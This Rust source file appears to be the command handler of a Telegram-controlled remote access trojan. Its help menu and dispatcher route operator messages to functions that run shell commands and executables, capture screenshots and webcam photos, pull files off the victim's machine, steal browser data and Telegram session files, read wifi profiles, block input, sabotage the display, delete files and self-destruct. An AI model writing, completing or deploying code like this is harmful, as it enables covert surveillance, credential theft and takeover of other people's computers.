use reqwest::blocking::Client;
use crate::telegram::api::{send_message, send_file};
use crate::sysinfo::get_system_info;
use crate::commands::{exec, sys, admin, stealer, fs, fun};

pub fn handle_command(client: &Client, text: &str) {
    let parts: Vec<&str> = text.splitn(2, ' ').collect();
    let cmd = parts[0];
    let args = if parts.len() > 1 { parts[1].trim() } else { "" };
    let clean_cmd = cmd.trim_start_matches(&['#', '/'][..]);

    match clean_cmd {
        "help" | "h" => {
            let help_msg = "<b>Commands:</b>\n\n\
            <b>Info:</b>\n\
            <code>#status</code> / <code>#st</code> — sysinfo\n\
            <code>#help</code> / <code>#h</code> — this menu\n\n\
            <b>Exec:</b>\n\
            <code>#cmd</code> / <code>#c</code> &lt;cmd&gt; — CMD\n\
            <code>#exec</code> / <code>#e</code> &lt;path&gt; — run exe\n\
            <code>#msg</code> / <code>#m</code> &lt;text&gt; — MessageBox\n\
            <code>#ps</code> / <code>#p</code> — processes\n\
            <code>#kp</code> &lt;pid&gt; — kill PID\n\n\
            <b>Sabotage:</b>\n\
            <code>#flip</code> — rotate screen 180\n\
            <code>#mouse</code> — swap mouse buttons\n\
            <code>#desktop</code> — hide desktop icons\n\
            <code>#wallpaper</code> &lt;path&gt; — change wallpaper\n\
            <code>#block</code> &lt;secs&gt; — block input\n\n\
            <b>Surveillance:</b>\n\
            <code>#s</code> — screenshot\n\
            <code>#cam</code> — webcam\n\
            <code>#d</code> &lt;path&gt; — download file\n\
            <code>#steal</code> — browser data\n\
            <code>#tg</code> — Telegram tdata\n\n\
            <b>System:</b>\n\
            <code>#sd</code> — shutdown\n\
            <code>#r</code> — reboot\n\
            <code>#k</code> — self-destruct\n\
            <code>#ls</code> &lt;path&gt; — list files\n\
            <code>#rm</code> &lt;path&gt; — delete\n\
            <code>#mv</code> &lt;src&gt;|&lt;dst&gt; — move\n\
            <code>#apps</code> — installed apps\n\
            <code>#wifi</code> — wifi profiles\n\
            <code>#ip</code> — ip config";
            send_message(client, help_msg);
        }
        "status" | "st"   => send_message(client, &get_system_info()),
        "cmd" | "c"        => exec::cmd(client, args),
        "exec" | "e"       => exec::exec(client, args),
        "msg" | "m"        => exec::msg(client, args),
        "ps" | "p"         => sys::ps(client),
        "killpid" | "kp"   => sys::killpid(client, args),
        "screenshot" | "s" => sys::screenshot(client),
        "download" | "d" | "dl" => sys::download(client, args),
        "wifi"             => sys::wifi(client),
        "ip"               => sys::ipinfo(client),
        "webcam" | "cam" => {
            send_message(client, "<b>Webcam</b>\n<pre>capturing...</pre>");
            match crate::features::webcam::take_photo() {
                Some(path) => { send_file(client, &path); let _ = std::fs::remove_file(path); }
                None => send_message(client, "<b>Error</b>\n<pre>webcam not found</pre>"),
            }
        }
        // NEW: sabotage commands
        "flip"             => fun::screen_flip(client),
        "mouse"            => fun::swap_mouse(client),
        "desktop"          => fun::hide_desktop(client),
        "wallpaper" | "wp" => fun::set_wallpaper(client, args),
        "block"            => fun::block_input(client, args),
        "shutdown" | "sd"  => admin::shutdown(client),
        "reboot" | "r"     => admin::reboot(client),
        "kill" | "k"       => admin::kill(client),
        "steal"            => stealer::steal(client),
        "tg" | "telegram"  => stealer::steal_telegram(client),
        "ls" | "dir"       => fs::list_dir(client, args),
        "rm" | "del"       => fs::remove(client, args),
        "mv" | "ren"       => fs::rename(client, args),
        "apps"             => sys::list_apps(client),
        "uninstall"        => sys::uninstall_app(client, args),
        other => {
            send_message(client, &format!("<b>Unknown:</b> <code>{}</code>\nType <code>#help</code>", other));
        }
    }
}
